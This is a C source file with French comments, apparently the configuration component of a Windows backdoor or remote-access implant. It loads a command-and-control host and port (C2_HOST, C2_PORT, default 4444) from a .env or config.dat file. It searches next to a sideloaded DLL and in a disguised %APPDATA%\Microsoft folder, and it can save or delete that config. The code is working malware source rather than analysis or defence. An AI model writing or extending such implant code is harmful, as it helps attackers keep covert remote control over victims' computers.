#include <windows.h>
#include <stdio.h>
#include <string.h>
#include <stdlib.h>
#include <shlobj.h>
#include "config.h"

#define CONFIG_LINE_MAX 512

void get_config_path(char *path, size_t max_len) {
    char appdata[MAX_PATH];
    if (SUCCEEDED(SHGetFolderPathA(NULL, CSIDL_APPDATA, NULL, 0, appdata))) {
        snprintf(path, max_len, "%s\\Microsoft\\config.dat", appdata);
    } else {
        snprintf(path, max_len, "C:\\Windows\\Temp\\config.dat");
    }
}

/* Dossier %APPDATA%\Microsoft utilisé pour .env / config.dat. */
static void config_dir_appdata(char *out, size_t max_len) {
    char appdata[MAX_PATH];
    if (SUCCEEDED(SHGetFolderPathA(NULL, CSIDL_APPDATA, NULL, 0, appdata))) {
        snprintf(out, max_len, "%s\\Microsoft", appdata);
    } else {
        snprintf(out, max_len, "C:\\Windows\\Temp");
    }
}

static char *config_trim(char *s) {
    while (*s == ' ' || *s == '\t' || *s == '\r' || *s == '\n') s++;
    char *end = s + strlen(s);
    while (end > s && (end[-1] == ' ' || end[-1] == '\t' ||
                       end[-1] == '\r' || end[-1] == '\n'))
        *--end = '\0';
    return s;
}

static void config_strip_quotes(char *v) {
    size_t n = strlen(v);
    if (n >= 2 && ((v[0] == '"' && v[n - 1] == '"') ||
                   (v[0] == '\'' && v[n - 1] == '\''))) {
        memmove(v, v + 1, n - 2);
        v[n - 2] = '\0';
    }
}

static int config_load_at(const char *path, char *ip_out, int *port_out) {
    FILE *f = fopen(path, "r");
    if (!f) return -1;

    if (fscanf(f, "%63s %d", ip_out, port_out) != 2) {
        fclose(f);
        return -1;
    }
    fclose(f);
    return 0;
}

/* Format .env :
 *   C2_HOST=192.168.219.1
 *   C2_PORT=4444
 * Les lignes vides et commentaires (#) sont ignorés. */
int config_load_env(const char *dir, char *ip_out, size_t ip_len, int *port_out) {
    if (!dir || !dir[0] || !ip_out || ip_len == 0 || !port_out) return -1;

    char path[MAX_PATH];
    snprintf(path, sizeof(path), "%s\\.env", dir);

    FILE *f = fopen(path, "r");
    if (!f) return -1;

    char host[64] = {0};
    int port = 0;
    char line[CONFIG_LINE_MAX];

    while (fgets(line, sizeof(line), f)) {
        char *s = config_trim(line);
        if (!*s || *s == '#') continue;

        char *eq = strchr(s, '=');
        if (!eq) continue;
        *eq = '\0';

        char *key = config_trim(s);
        char *val = config_trim(eq + 1);
        config_strip_quotes(val);

        if (_stricmp(key, "C2_HOST") == 0 || _stricmp(key, "C2_IP") == 0) {
            strncpy(host, val, sizeof(host) - 1);
            host[sizeof(host) - 1] = '\0';
        } else if (_stricmp(key, "C2_PORT") == 0) {
            port = atoi(val);
        }
    }
    fclose(f);

    if (!host[0]) return -1;
    if (port <= 0 || port > 65535) port = 4444;

    strncpy(ip_out, host, ip_len - 1);
    ip_out[ip_len - 1] = '\0';
    *port_out = port;
    return 0;
}

int config_load_any(const char *dir, char *ip_out, size_t ip_len, int *port_out) {
    char appdata_dir[MAX_PATH];
    char legacy_ip[64];
    config_dir_appdata(appdata_dir, sizeof(appdata_dir));

    if (dir && dir[0]) {
        /* 1. .env à côté de la DLL (WebCache, dossier du loader, ...) */
        if (config_load_env(dir, ip_out, ip_len, port_out) == 0) return 0;

        /* 2. config.dat à côté de la DLL (rétro-compatibilité) */
        if (config_load_path(dir, legacy_ip, port_out) == 0) {
            strncpy(ip_out, legacy_ip, ip_len - 1);
            ip_out[ip_len - 1] = '\0';
            return 0;
        }
    }

    /* 3. .env dans %APPDATA%\Microsoft */
    if (config_load_env(appdata_dir, ip_out, ip_len, port_out) == 0) return 0;

    /* 4. %APPDATA%\Microsoft\config.dat */
    if (config_load(legacy_ip, port_out) == 0) {
        strncpy(ip_out, legacy_ip, ip_len - 1);
        ip_out[ip_len - 1] = '\0';
        return 0;
    }

    return -1;
}

int config_load(char *ip_out, int *port_out) {
    char path[MAX_PATH];
    get_config_path(path, sizeof(path));
    return config_load_at(path, ip_out, port_out);
}

int config_remove(void) {
    char path[MAX_PATH];
    get_config_path(path, sizeof(path));

    if (remove(path) == 0) {
        return 0; /* Succès */
    }
    return -1;
}

int config_save(const char *ip, int port) {
    char path[MAX_PATH];
    get_config_path(path, sizeof(path));

    FILE *f = fopen(path, "w");
    if (!f) return -1;

    fprintf(f, "%s %d\n", ip, port);
    fclose(f);
    return 0;
}

int config_load_path(const char *dir, char *ip_out, int *port_out) {
    char path[MAX_PATH];
    snprintf(path, sizeof(path), "%s\\config.dat", dir);
    return config_load_at(path, ip_out, port_out);
}

int config_save_path(const char *dir, const char *ip, int port) {
    char path[MAX_PATH];
    snprintf(path, sizeof(path), "%s\\config.dat", dir);

    FILE *f = fopen(path, "w");
    if (!f) return -1;

    fprintf(f, "%s %d\n", ip, port);
    fclose(f);
    return 0;
}
